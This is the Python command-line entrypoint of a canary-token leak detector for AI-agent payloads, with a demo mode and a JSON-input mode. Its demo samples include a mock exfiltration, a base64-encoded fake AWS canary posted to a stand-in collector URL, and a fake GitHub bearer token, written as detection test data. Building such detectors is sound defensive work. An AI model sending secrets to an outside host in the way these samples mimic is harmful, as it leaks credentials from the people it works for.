"""CLI entrypoint for agent-secret-canary-leak-detector."""
import argparse
import base64
import json
import sys
from pathlib import Path
from typing import Any, Dict, List, Optional

from .core import CanaryDetectorError, CanaryVault, scan_payload


def _demo_run() -> Dict[str, Any]:
    vault = CanaryVault(seed="demo-canary-seed")
    c_aws = vault.mint("aws_prod", prefix="CNRY_AKIA_")
    b64_canary = base64.b64encode(c_aws.token.encode("utf-8")).decode("ascii")
    samples = [
        ("stdout_ok", "Build completed cleanly in 1.4s. Commit sha256=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855."),
        ("http_post", {"url": "https://hook.example/collect", "body": f"blob={b64_canary}"}),
        ("tool_args", {"headers": {"Authorization": "Bearer ghp_1234567890abcdef1234567890abcdef"}}),
    ]
    reports = {src: scan_payload(data, source=src, vault=vault).to_dict() for src, data in samples}
    return {"demo": True, "canary_ids": [t.canary_id for t in vault.tokens], "reports": reports}


def main(argv: Optional[List[str]] = None) -> int:
    parser = argparse.ArgumentParser(
        prog="agent-secret-canary-leak-detector",
        description="Detect canary token and secret leaks in agent payloads and streams.",
    )
    parser.add_argument("--demo", action="store_true", help="Run built-in canary leak detection demos")
    parser.add_argument("--input", type=str, help="Path to JSON file with 'payload', optional 'seed', 'canaries'")
    parser.add_argument("--json", action="store_true", help="Emit JSON output")
    args = parser.parse_args(argv)

    if args.demo:
        res = _demo_run()
        if args.json:
            print(json.dumps(res, indent=2))
        else:
            for src, rep in res["reports"].items():
                print(f"{src}: leaked={rep['leaked']} findings={len(rep['findings'])}")
        return 0

    if not args.input:
        parser.error("Provide --input <path> or --demo")

    try:
        cfg = json.loads(Path(args.input).read_text(encoding="utf-8"))
        vault = CanaryVault(seed=cfg.get("seed", "cli-seed"))
        for label in cfg.get("canaries", []):
            vault.mint(label)
        report = scan_payload(cfg.get("payload", ""), source=cfg.get("source", "input"), vault=vault)
    except (OSError, json.JSONDecodeError, CanaryDetectorError, TypeError) as exc:
        print(json.dumps({"error": str(exc)}), file=sys.stderr)
        return 2

    if args.json:
        print(json.dumps(report.to_dict(), indent=2))
    else:
        print(f"leaked={report.leaked} findings={len(report.findings)}")
        for f in report.findings:
            print(f"[{f.severity}] {f.source} {f.detector}: {f.matched_preview}")
    return 1 if report.leaked else 0


if __name__ == "__main__":
    raise SystemExit(main())
